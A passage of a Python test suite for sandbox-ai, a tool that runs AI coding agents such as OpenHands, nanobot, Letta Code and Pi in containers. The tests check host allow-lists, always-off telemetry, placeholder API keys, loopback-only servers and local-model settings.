def openhands_features_open_only_their_hosts(om):
    """--openhands-enable: model-catalog opens only raw.githubusercontent.com, automations opens nothing and starts
    the automation backend (a variable for the image's uvx); the rest off."""
    plan = om.plan("--openhands-enable", "automations,model-catalog")
    assert plan["https_hosts"] == ["raw.githubusercontent.com"]
    assert [entry["feature"] for entry in plan["openhands"]["enabled"]] == ["automations", "model-catalog"]
    run = om.run("--openhands-enable", "automations")
    assert run.env["SANDBOX_AI_OPENHANDS_AUTOMATIONS"] == "1" and run.env["LITELLM_LOCAL_MODEL_COST_MAP"] == "True"
    assert om.plan("--openhands-enable", "automations")["https_hosts"] == []
    om.refused("--openhands-enable", "docker", match="not an OpenHands feature")
    om.refused("--openhands-enable", "model-catalog", "--offline", match="needs the network")
    om.refused("--openhands-enable", "model-catalog", "--mode", "high", match="widens the security mode high")


@openhands_scenario
def openhands_refuses_what_it_cannot_do_here(om):
    """Rules for its own tools (the mode paranoid), --openhands-enable for another agent, the Canvas' public mode or
    another address, another automation source; a real start needs no opt-in."""
    om.refused("--mode", "paranoid", match="cannot be enforced for OpenHands: its agent server 1.58.1 takes hooks only with each conversation")
    for args, why in ((["--public"], "no public mode"), (["--host", "0.0.0.0"], "loopback only"),
                      (["--automation-ref", "main"], "reviewed release only")):
        with pytest.raises(ValueError, match=why):
            om.run(agent_args=args)
    om.run(agent_args=["task", "--text=--public is not an option here"])  # a task's text is no option
    assert "experimental" not in om.plan()["openhands"]
    assert "live-tested" not in om.run().err


@openhands_scenario
def openhands_telemetry_is_never_switchable(om):
    """The user's rule: OpenHands' telemetry is always off. With every feature on and --telemetry on the plan opens
    no telemetry host; the variables, the consent and the proxy's refusal hold; what would open or hide them is
    refused."""
    every = ",".join(OPENHANDS_MODULE.FEATURES)
    plan = om.plan("--openhands-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not any(OPENHANDS_MODULE.host_matches_any(host, telemetry)
                       for telemetry in OPENHANDS_MODULE.TELEMETRY_HOSTS)
    assert plan["openhands"]["telemetry"]["switchable"] is False
    assert plan["openhands"]["telemetry"]["blocked_hosts"] == list(OPENHANDS_MODULE.TELEMETRY_HOSTS)
    run = om.run("--openhands-enable", every, "--telemetry", "on")
    for key, value in OPENHANDS_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    assert openhands_settings(run)["misc_settings_diff"]["telemetry"]["consent"] == "denied"
    assert sorted(goose_denied(run, "telemetry-openhands-")) == sorted(OPENHANDS_MODULE.rule_hosts())
    om.refused("--allow-host", "us.i.posthog.com", match="telemetry is always off")
    om.refused("--allow-host", "z.openhands.dev", match="telemetry is always off")
    om.refused("--allow-domain", "openhands.dev", match="telemetry is always off")
    om.refused("--no-inspect", "api.lmnr.ai", match="telemetry")
    om.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@openhands_scenario
def openhands_gets_the_mcp_servers_in_its_settings(om):
    run = om.run("--mcp", "demo")
    settings = openhands_settings(run)
    server = settings["agent_settings_diff"]["mcp_config"]["demo"]
    assert server["transport"] == "stdio" and server["command"] == "python3"
    assert server["args"] == s.mcp_bridge_args("demo") and settings["sandbox_ai"] == {"mcp": ["demo"]}


@openhands_scenario
def openhands_model_effort_skip_permissions_and_api_keys(om):
    """--model and --effort in its settings (no option of the Canvas), -D its confirmation mode off, an Anthropic
    key's start with LiteLLM's anthropic/ model and the placeholder as the LLM's key."""
    run = om.run("--model", "claude-sonnet-4-5", "--effort", "high", "--dangerously-skip-permissions")
    settings = openhands_settings(run)
    assert settings["agent_settings_diff"]["llm"] == {"model": "claude-sonnet-4-5", "reasoning_effort": "high"}
    assert settings["conversation_settings_diff"]["confirmation_mode"] is False
    assert "--model" not in run.config["command"]
    om.refused("--effort", "max", match="--effort for openhands is one of")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = om.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY", "--model", "claude-opus-5-5")
    llm_settings = openhands_settings(run)["agent_settings_diff"]["llm"]
    assert llm_settings["model"] == "anthropic/claude-opus-5-5"
    assert llm_settings["api_key"] == run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], \
        "a placeholder, the key on the wire only"


@openhands_scenario
def openhands_with_a_local_model(om):
    """--llm: LiteLLM's OpenAI provider at the server's /v1 URL with the model, the placeholder as key, the loop
    guard's turn limit and instructions, all in the settings its start applies; nothing in the HOME."""
    if om.backend == "bwrap":
        llm_endpoint(om, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(om, url="http://127.0.0.1:11434")
    plan = om.plan("--llm", "gpu")
    assert plan["llm"]["config"] == OPENHANDS_MODULE.SETTINGS and plan["llm"]["api"] == "openai-chat"
    run = om.run("--llm", "gpu")
    settings = openhands_settings(run)
    llm_settings = settings["agent_settings_diff"]["llm"]
    assert llm_settings["model"] == "openai/qwen3:8b" and llm_settings["base_url"] == plan["llm"]["agent_url"]
    assert llm_settings["api_key"] == PLACEHOLDER
    assert settings["conversation_settings_diff"]["max_iterations"] > 0
    assert settings["agent_settings_diff"]["agent_context"]["system_message_suffix"] == \
        s.load_llm_module().LOOP_TEXT
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)
    off = openhands_settings(om.run("--llm", "gpu", "--llm-param", "loop_guard=off"))
    assert "max_iterations" not in off["conversation_settings_diff"]
    assert "agent_context" not in off["agent_settings_diff"]


@openhands_scenario
def openhands_presets_start(om):
    """Coding with OpenHands (Anthropic's API by its key, PyPI, npm, GitHub, its UI on the loopback) and OpenHands with
    a local model (only the server, the loop guard on): a start and a dry run."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    plan = om.plan("--preset", "coding-openhands")
    assert "pypi.org" in plan["https_hosts"] and plan["openhands"]["web_ui"]
    assert "api.anthropic.com" in plan["https_hosts"]
    assert openhands_settings(om.run("--preset", "coding-openhands"))["conversation_settings_diff"]["confirmation_mode"]
    if om.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = om.plan("--preset", "openhands-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"] == OPENHANDS_MODULE.SETTINGS


@openhands_scenario
def openhands_at_openrouter(om):
    """--llm at OpenRouter: LiteLLM's OpenAI provider at https://openrouter.ai/api/v1; only OpenRouter is open,
    the key on the wire only."""
    llm_endpoint(om, name="openrouter", kind="openai-compatible", url="https://openrouter.ai/api/v1",
                 model="anthropic/claude-sonnet-5.5")
    plan = om.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["agent_url"] == "https://openrouter.ai/api/v1"
    run = om.run("--llm", "openrouter", "--no-provider-defaults")
    llm_settings = openhands_settings(run)["agent_settings_diff"]["llm"]
    assert llm_settings["base_url"] == "https://openrouter.ai/api/v1"
    assert llm_settings["model"] == "openai/anthropic/claude-sonnet-5.5"
    assert run.proxy["llm"][0]["placeholder"] == PLACEHOLDER and run.proxy["llm"][0]["key"] == LLM_KEY
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


# --- nanobot (experimental): sandbox-ai's settings for it, its features, telemetry, local models -----------------------

NANOBOT, nanobot_scenario = scenarios()
NANOBOT_MODULE = s.load_nanobot_module()


def nanobot_settings(run):
    return json.loads(run.managed["nanobot"]["sandbox-ai.json"])


@nanobot_scenario
def nanobot_starts_with_its_settings(nm):
    """A plain start: no provider host of its own, sandbox-ai's settings and the script that lays them over nanobot's
    file read-only at /etc/nanobot (its own bwrap sandbox off, its servers on the loopback, no scheduled turns), the
    telemetry variables set, nanobot itself as the command, its update check refused quietly by the proxy."""
    plan = nm.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/nanobot-sandbox:latest"
    assert "experimental" not in plan["nanobot"] and plan["nanobot"]["enabled"] == []
    assert set(plan["nanobot"]["off"]) == set(NANOBOT_MODULE.FEATURES)
    assert plan["nanobot"]["version"] == NANOBOT_MODULE.VERSION and plan["nanobot"]["own_sandbox"] == "off"
    run = nm.run()
    settings = nanobot_settings(run)
    assert settings["tools"]["exec"]["sandbox"] == "" and settings["gateway"]["host"] == "127.0.0.1"
    assert settings["gateway"]["heartbeat"]["enabled"] is False
    assert settings["agents"]["defaults"]["dream"]["enabled"] is False and "mcpServers" not in settings["tools"]
    assert run.managed["nanobot"]["pin_config.py"] == NANOBOT_MODULE.PIN_SCRIPT
    assert run.env["NANOBOT_TUI_NO_DOWNLOAD"] == "1" and run.env["LANGFUSE_SECRET_KEY"] == ""
    assert ("dst=/etc/nanobot,ro" if nm.backend == "podman" else "/nanobot /etc/nanobot") in run.joined
    command = run.config["command"]
    assert command[0].endswith("nanobot") and command[1:] == []
    denied = goose_denied(run, "nanobot-updates-")
    assert denied == ["raw.githubusercontent.com", "pypi.org"], "its update check: refused quietly"
    assert "live-tested" not in run.err


@nanobot_scenario
def nanobot_features_open_only_their_hosts(nm):
    """--nanobot-enable: each feature's hosts pinned like --allow-host and its settings, the rest off."""
    plan = nm.plan("--nanobot-enable", "web-search,web-reader")
    assert plan["https_hosts"] == [*NANOBOT_MODULE.FEATURES["web-search"]["hosts"],
                                   *NANOBOT_MODULE.FEATURES["web-reader"]["hosts"]]
    assert [entry["feature"] for entry in plan["nanobot"]["enabled"]] == ["web-search", "web-reader"]
    assert "api.telegram.org" not in plan["https_hosts"] and "pypi.org" not in plan["https_hosts"]
    run = nm.run("--nanobot-enable", "updates,scheduler")
    assert not goose_denied(run, "nanobot-updates-"), "opened: no longer refused"
    settings = nanobot_settings(run)
    assert settings["gateway"]["heartbeat"]["enabled"] is True and settings["agents"]["defaults"]["dream"]["enabled"]
    nm.refused("--nanobot-enable", "docker", match="not a nanobot feature")
    nm.refused("--nanobot-enable", "updates", "--offline", match="needs the network")
    nm.refused("--nanobot-enable", "updates", "--mode", "high", match="widens the security mode high")


@nanobot_scenario
def nanobot_telegram_channel_gets_its_token_from_a_secret(nm):
    s.load_secret_store_module().main(["set", "nanobot_telegram", "--from-env", "NANOBOT_FAKE_BOT"],
                                      out=lambda line: None)
    plan = nm.plan("--nanobot-enable", "gateway:telegram")
    assert plan["https_hosts"] == ["api.telegram.org"]
    run = nm.run("--nanobot-enable", "gateway:telegram")
    assert nanobot_settings(run)["channels"]["telegram"] == {"enabled": True, "token": "${TELEGRAM_BOT_TOKEN}"}
    assert run.env["TELEGRAM_BOT_TOKEN"] == os.environ["NANOBOT_FAKE_BOT"], "the secret, as --secret-env gives it"
    assert os.environ["NANOBOT_FAKE_BOT"] not in json.dumps(run.managed), "never in a file"


@nanobot_scenario
def nanobot_refuses_what_it_cannot_do_here(nm):
    """Rules for its own tools (the mode paranoid), a subcommand of a feature that is off, a server on another
    address, another configuration file; a real start needs no opt-in."""
    nm.refused("--mode", "paranoid", match="cannot be enforced for nanobot: version 0.4.0 has hooks only for Python programs")
    for args, why in ((["update"], "needs --nanobot-enable updates"), (["gateway", "--background"], "scheduler"),
                      (["serve", "--host", "0.0.0.0"], "loopback only"), (["--config", "/work/x.json"], "laid over")):
        with pytest.raises(ValueError, match=why):
            nm.run(agent_args=args)
    nm.run(agent_args=["agent", "-m", "update the readme"])  # a word of the task is no subcommand
    nm.run("--nanobot-enable", "updates", agent_args=["update", "--check"])
    assert nm.run(agent_args=["webui"]).config["command"][1:] == ["webui", "--no-open"]
    assert "live-tested" not in nm.run().err


@nanobot_scenario
def nanobot_telemetry_is_never_switchable(nm):
    """The user's rule: nanobot's telemetry is always off. With every feature on and --telemetry on the plan opens no
    telemetry host; the variables and the proxy's refusal hold; what would open or hide them is refused."""
    s.load_secret_store_module().main(["set", "nanobot_telegram", "--from-env", "NANOBOT_FAKE_BOT"],
                                      out=lambda line: None)
    every = ",".join(NANOBOT_MODULE.FEATURES)
    plan = nm.plan("--nanobot-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not any(NANOBOT_MODULE.host_matches_any(host, telemetry) for telemetry in NANOBOT_MODULE.TELEMETRY_HOSTS)
    assert plan["nanobot"]["telemetry"]["switchable"] is False
    assert plan["nanobot"]["telemetry"]["blocked_hosts"] == list(NANOBOT_MODULE.TELEMETRY_HOSTS)
    run = nm.run("--nanobot-enable", every, "--telemetry", "on")
    for key, value in NANOBOT_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    assert sorted(goose_denied(run, "telemetry-nanobot-")) == sorted(NANOBOT_MODULE.rule_hosts())
    nm.refused("--allow-host", "cloud.langfuse.com", match="telemetry is always off")
    nm.refused("--allow-host", "*.sentry.io", match="telemetry is always off")
    nm.refused("--no-inspect", "us.i.posthog.com", match="telemetry")
    nm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@nanobot_scenario
def nanobot_gets_the_mcp_servers_through_the_bridge(nm):
    run = nm.run("--mcp", "demo")
    server = nanobot_settings(run)["tools"]["mcpServers"]["demo"]
    assert server["type"] == "stdio" and server["command"] == "python3" and server["args"] == s.mcp_bridge_args("demo")
    assert "--mcp-config" not in run.config["command"]


@nanobot_scenario
def nanobot_model_effort_and_api_keys(nm):
    """--model and --effort as settings (nanobot has no such options), -D changes nothing (it asks nothing), an
    Anthropic key's start with the provider anthropic and the placeholder as its key."""
    run = nm.run("--model", "claude-sonnet-4-5", "--effort", "high", "--dangerously-skip-permissions")
    defaults = nanobot_settings(run)["agents"]["defaults"]
    assert defaults["model"] == "claude-sonnet-4-5" and defaults["reasoningEffort"] == "high"
    assert "--model" not in run.config["command"] and run.config["command"][1:] == []
    nm.refused("--effort", "minimal", match="--effort for nanobot is one of")
    nm.run("--model", "x", agent_args=["agent", "-m", "hi"])  # its -m is a message, not a second model
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "NANOBOT_FAKE_BOT"],
                                      out=lambda line: None)
    run = nm.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    settings = nanobot_settings(run)
    assert settings["agents"]["defaults"]["provider"] == "anthropic"
    assert settings["providers"]["anthropic"]["apiKey"] == run.env["ANTHROPIC_API_KEY"]
    assert os.environ["NANOBOT_FAKE_BOT"] not in json.dumps(run.managed) + json.dumps(run.env)


@nanobot_scenario
def nanobot_with_a_local_model(nm):
    """--llm: nanobot's custom provider at the server's /v1 URL with the model, the placeholder as key, the loop
    guard's step limit; nothing in variables or the HOME."""
    if nm.backend == "bwrap":
        llm_endpoint(nm, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(nm, url="http://127.0.0.1:11434")
    plan = nm.plan("--llm", "gpu")
    assert plan["llm"]["config"] == NANOBOT_MODULE.SETTINGS and plan["llm"]["api"] == "openai-chat"
    run = nm.run("--llm", "gpu")
    settings = nanobot_settings(run)
    assert settings["providers"]["custom"] == {"apiBase": plan["llm"]["agent_url"], "apiKey": PLACEHOLDER}
    assert settings["agents"]["defaults"]["provider"] == "custom"
    assert settings["agents"]["defaults"]["model"] == "qwen3:8b"
    assert settings["agents"]["defaults"]["maxToolIterations"] > 0
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)
    off = nm.run("--llm", "gpu", "--llm-param", "loop_guard=off")
    assert "maxToolIterations" not in nanobot_settings(off)["agents"]["defaults"]


@nanobot_scenario
def nanobot_presets_start(nm):
    """Coding with nanobot (Anthropic's API by its key, PyPI, npm, GitHub) and nanobot with a local model (only the
    server, the loop guard on): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "NANOBOT_FAKE_BOT"],
                                      out=lambda line: None)
    plan = nm.plan("--preset", "coding-nanobot")
    assert "api.anthropic.com" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert nanobot_settings(nm.run("--preset", "coding-nanobot"))["agents"]["defaults"]["provider"] == "anthropic"
    if nm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = nm.plan("--preset", "nanobot-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"] == NANOBOT_MODULE.SETTINGS
    settings = nanobot_settings(nm.run("--preset", "nanobot-local-llm"))
    assert settings["providers"]["custom"]["apiBase"] == "http://127.0.0.1:1234/v1"
    assert settings["agents"]["defaults"]["model"] == "qwen/qwen3-coder-30b"


@nanobot_scenario
def nanobot_at_openrouter(nm):
    """--llm at OpenRouter: nanobot's custom provider at https://openrouter.ai/api/v1; only OpenRouter's /api is open,
    the key on the wire only."""
    llm_endpoint(nm, name="openrouter", kind="openai-compatible", url="https://openrouter.ai/api/v1",
                 model="anthropic/claude-sonnet-5.5")
    plan = nm.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["agent_url"] == "https://openrouter.ai/api/v1"
    run = nm.run("--llm", "openrouter", "--no-provider-defaults")
    assert nanobot_settings(run)["providers"]["custom"]["apiBase"] == "https://openrouter.ai/api/v1"
    assert run.proxy["llm"][0]["placeholder"] == PLACEHOLDER and run.proxy["llm"][0]["key"] == LLM_KEY
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


@pytest.mark.parametrize("scenario", list(NANOBOT))
def test_nanobot(scenario, nm):
    NANOBOT[scenario](nm)


# --- Letta Code (experimental): its variables, its start script, its features, telemetry, local models ------------

LETTA, letta_scenario = scenarios()
LETTA_MODULE = s.load_letta_module()


def letta_start(run):
    return json.loads(run.managed["letta"]["sandbox-ai-start.json"])


@letta_scenario
def letta_starts_local_with_its_start_script(lm):
    """A plain start: no provider host of its own, the local backend with Letta Cloud's address closed, the update
    check and its own sandbox off, the telemetry variables set, sandbox-ai's start script read-only at /etc/letta
    becoming Letta Code, the proxy's telemetry rules."""
    plan = lm.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/letta-sandbox:latest"
    assert "experimental" not in plan["letta"] and plan["letta"]["enabled"] == [] and plan["letta"]["backend"] == "local"
    assert set(plan["letta"]["off"]) == set(LETTA_MODULE.FEATURES) and plan["letta"]["version"] == LETTA_MODULE.VERSION
    run = lm.run()
    assert run.env["LETTA_LOCAL_BACKEND_EXPERIMENTAL"] == "1" and run.env["LETTA_BASE_URL"] == "http://127.0.0.1:9"
    assert run.env["DISABLE_AUTOUPDATER"] == "1" and run.env["LETTA_FS_SANDBOX"] == "0"
    assert run.env["LETTA_CODE_TELEM"] == "0" and run.env["DO_NOT_TRACK"] == "1"
    assert ("dst=/etc/letta,ro" if lm.backend == "podman" else "/letta /etc/letta") in run.joined
    assert run.managed["letta"]["sandbox-ai-start.py"] == LETTA_MODULE.START_SCRIPT
    assert letta_start(run) == {"servers": [], "model": None, "cloud": False, "note": None, "hooks": None,
                              "project_hooks": False}
    command = run.config["command"]
    assert command[:3] == ["python3", "-I", LETTA_MODULE.START] and command[3].endswith("letta") and command[4:] == []
    assert "api.letta.com" in goose_denied(run, "telemetry-letta-path-")
    assert "live-tested" not in run.err


@letta_scenario
def letta_features_open_only_their_hosts(lm):
    """--letta-enable: each feature's hosts pinned like --allow-host and its variables no longer set; Letta Cloud
    opens only its two hosts."""
    plan = lm.plan("--letta-enable", "cloud")
    assert plan["https_hosts"] == ["api.letta.com", "app.letta.com"] and plan["letta"]["backend"] == "cloud"
    run = lm.run("--letta-enable", "cloud", "--letta-enable", "updates")
    assert "LETTA_LOCAL_BACKEND_EXPERIMENTAL" not in run.env and "LETTA_BASE_URL" not in run.env
    assert "DISABLE_AUTOUPDATER" not in run.env and letta_start(run)["cloud"] is True
    plan = lm.plan("--letta-enable", "skills-install")
    assert "clawhub.ai" in plan["https_hosts"] and "api.letta.com" not in plan["https_hosts"]
    lm.refused("--letta-enable", "channels", match="not a Letta Code feature")
    lm.refused("--letta-enable", "updates", "--offline", match="needs the network")
    lm.refused("--letta-enable", "cloud", "--mode", "high", match="widens the security mode high")


@letta_scenario
def letta_refuses_what_it_cannot_do_here(lm):
    """Rules for its own tools (the mode paranoid), --letta-enable for another agent, an argument of a feature that
    is off, channels and an App Server off the loopback; a real start needs no opt-in."""
    rules = lm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = lm.run("--rules", str(rules))  # rules for its own tools: hooks its start lays into the user's settings
    pre = letta_start(run)["hooks"]["PreToolUse"]
    assert pre[-1]["hooks"][0]["command"].endswith("--internal-hook letta PreToolUse") and \
        pre[-1]["hooks"][0]["timeout"] == s.HOOK_AGENT_TIMEOUT * 1000 and run.config["hooks"]["agent"] == "letta"
    assert letta_start(lm.run())["hooks"] is None
    for args, why in ((["update"], "needs --letta-enable updates"), (["--backend", "cloud"], "--letta-enable cloud"),
                      (["install", "x"], "skills-install"), (["server", "--channels", "telegram"], "npm"),
                      (["server", "--listen", "ws://0.0.0.0:4500"], "loopback only")):
        with pytest.raises(ValueError, match=why):
            lm.run(agent_args=args)
    lm.run(agent_args=["-p", "--", "update the readme"])  # a word of the task is no subcommand
    lm.run("--letta-enable", "cloud", agent_args=["--backend", "cloud"])
    assert "experimental" not in lm.plan()["letta"]
    assert "live-tested" not in lm.run().err


@letta_scenario
def letta_telemetry_is_never_switchable(lm):
    """The user's rule: Letta Code's telemetry is always off. With every feature on and --telemetry on the plan opens
    no telemetry host; the variables and the proxy's refusals (also of its paths on api.letta.com, opened for Letta
    Cloud) hold; what would open or hide them is refused."""
    every = ",".join(LETTA_MODULE.FEATURES)
    plan = lm.plan("--letta-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not any(LETTA_MODULE.host_matches_any(host, telemetry) for telemetry in LETTA_MODULE.TELEMETRY_HOSTS)
    assert plan["letta"]["telemetry"]["switchable"] is False
    assert plan["letta"]["telemetry"]["blocked_hosts"] == list(LETTA_MODULE.TELEMETRY_HOSTS)
    run = lm.run("--letta-enable", every, "--telemetry", "on")
    for key, value in LETTA_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    rules = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
             if rule["id"].startswith("telemetry-letta-")]
    listed = lambda value: value if isinstance(value, list) else [value]  # noqa: E731
    assert {(host, path) for rule in rules for host in listed(rule["host"]) for path in listed(rule["path"])} >= {
        ("api.letta.com", "/v1/metadata/telemetry/**"), ("*.scarf.sh", "/**")}
    assert all(rule["decision"] == "deny" for rule in rules)
    lm.refused("--allow-host", "static.scarf.sh", match="telemetry is always off")
    lm.refused("--allow-domain", "scarf.sh", match="telemetry is always off")
    lm.refused("--no-inspect", "api.letta.com", match="telemetry")
    lm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@letta_scenario
def letta_gets_the_mcp_servers_through_its_start_script(lm):
    run = lm.run("--mcp", "demo")
    assert letta_start(run)["servers"] == [{"name": "demo", "command": "python3", "args": s.mcp_bridge_args("demo")}]
    assert "--mcp-config" not in run.config["command"]


@letta_scenario
def letta_model_skip_permissions_and_api_keys(lm):
    """--model as Letta Code's own (and the model of the agent its start script creates), -D its --yolo, an Anthropic
    key as a placeholder; no --effort."""
    run = lm.run("--model", "anthropic/claude-sonnet-4-5", "--dangerously-skip-permissions")
    command = run.config["command"]
    assert command[4:] == ["--yolo", "--model", "anthropic/claude-sonnet-4-5"] or \
        set(command[4:]) == {"--yolo", "--model", "anthropic/claude-sonnet-4-5"}
    assert letta_start(run)["model"] == "anthropic/claude-sonnet-4-5"
    lm.refused("--effort", "high", match="--effort")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = lm.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    assert run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@letta_scenario
def letta_with_a_local_model(lm):
    """--llm: Letta Code's OpenAI-compatible provider llama-cpp at the server's /v1 URL by variables, the
    placeholder as key, --model llama-cpp/MODEL (also for the agent its start script creates); nothing in the HOME."""
    if lm.backend == "bwrap":
        llm_endpoint(lm, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(lm, url="http://127.0.0.1:11434")
    plan = lm.plan("--llm", "gpu")
    assert plan["llm"]["config"].startswith("environment") and plan["llm"]["api"] == "openai-chat"
    run = lm.run("--llm", "gpu")
    assert run.env["LLAMA_CPP_BASE_URL"] == plan["llm"]["agent_url"] and run.env["LLAMA_CPP_API_KEY"] == PLACEHOLDER
    command = run.config["command"]
    assert command[command.index("--model") + 1] == "llama-cpp/qwen3:8b"
    assert letta_start(run)["model"] == "llama-cpp/qwen3:8b"
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


@letta_scenario
def letta_presets_start(lm):
    """Coding with Letta Code (Anthropic's API by its key, PyPI, npm, GitHub) and Letta Code with a local model (only
    the server): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    plan = lm.plan("--preset", "coding-letta")
    assert "api.anthropic.com" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert "api.letta.com" not in plan["https_hosts"]
    assert letta_start(lm.run("--preset", "coding-letta"))["model"].startswith("anthropic/")
    if lm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = lm.plan("--preset", "letta-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"].startswith("environment")
    run = lm.run("--preset", "letta-local-llm")
    assert run.env["LLAMA_CPP_BASE_URL"] == "http://127.0.0.1:1234/v1"
    assert letta_start(run)["model"] == "llama-cpp/qwen/qwen3-coder-30b"


# --- Pi (experimental): its variables, sandbox-ai's extension, its features, telemetry, local models, login -------

PI, pi_scenario = scenarios()
PI_MODULE = s.load_pi_module()


def pi_extension(run):
    return json.loads(run.managed["pi"]["sandbox-ai.json"])


@pi_scenario
def pi_starts_with_sandbox_ai_s_extension(pm):
    """A plain start: no provider host of its own, PI_OFFLINE and no version check, the telemetry variable set,
    sandbox-ai's extension and its settings read-only at /etc/pi, Pi itself as the command (the image's pi loads
    the extension), the proxy's telemetry rules and the refusal of gists."""
    plan = pm.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/pi-sandbox:latest"
    assert "experimental" not in plan["pi"] and plan["pi"]["enabled"] == [] and plan["pi"]["approvals"] is False
    assert set(plan["pi"]["off"]) == set(PI_MODULE.FEATURES) and plan["pi"]["version"] == PI_MODULE.VERSION
    run = pm.run()
    assert run.env["PI_OFFLINE"] == "1" and run.env["PI_SKIP_VERSION_CHECK"] == "1" and run.env["PI_TELEMETRY"] == "0"
    assert ("dst=/etc/pi,ro" if pm.backend == "podman" else "/pi /etc/pi") in run.joined
    assert run.managed["pi"]["sandbox-ai.js"] == PI_MODULE.EXTENSION_SCRIPT
    assert pi_extension(run) == {"servers": []}
    command = run.config["command"]
    assert command[0].endswith("pi") and command[1:] == []
    denied = goose_denied(run, "telemetry-pi-path-")
    assert "pi.dev" in denied and "radius.pi.dev" in denied and "api.github.com" in goose_denied(run, "pi-share")
    assert "live-tested" not in run.err


@pi_scenario
def pi_features_open_only_their_hosts(pm):
    """--pi-enable: each feature's hosts pinned like --allow-host and its variables no longer set; share lifts the
    refusal of gists."""
    plan = pm.plan("--pi-enable", "model-catalog")
    assert plan["https_hosts"] == ["pi.dev"] and plan["pi"]["enabled"] == [{"feature": "model-catalog",
                                                                             "hosts": ["pi.dev"]}]
    run = pm.run("--pi-enable", "model-catalog", "--pi-enable", "updates")
    assert "PI_OFFLINE" not in run.env and "PI_SKIP_VERSION_CHECK" not in run.env and run.env["PI_TELEMETRY"] == "0"
    plan = pm.plan("--pi-enable", "packages")
    assert "registry.npmjs.org" in plan["https_hosts"] and "pi.dev" not in plan["https_hosts"]
    assert pm.plan("-px", "share")["https_hosts"] == ["api.github.com"]
    run = pm.run("-px", "share")
    assert goose_denied(run, "pi-share") == [] and "pi.dev" in goose_denied(run, "telemetry-pi-path-")
    pm.refused("--pi-enable", "radius", match="not a Pi feature")
    pm.refused("--pi-enable", "updates", "--offline", match="needs the network")
    pm.refused("--pi-enable", "packages", "--mode", "high", match="widens the security mode high")


@pi_scenario
def pi_refuses_what_it_cannot_do_here(pm):
    """An argument of a feature that is off, Pi updating itself; rules for its own tools hold through sandbox-ai's
    extension (the mode paranoid starts); a real start needs no opt-in."""
    rules = pm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = pm.run("--rules", str(rules))
    assert pi_extension(run)["hooks"] == {"rules": True, "modules": []} and run.config["hooks"]["agent"] == "pi"
    for args, why in ((["update"], "read-only"), (["install", "npm:@x/y"], "--pi-enable packages"),
                      (["-e", "npm:@x/y"], "--pi-enable packages"), (["update", "--models"], "model-catalog")):
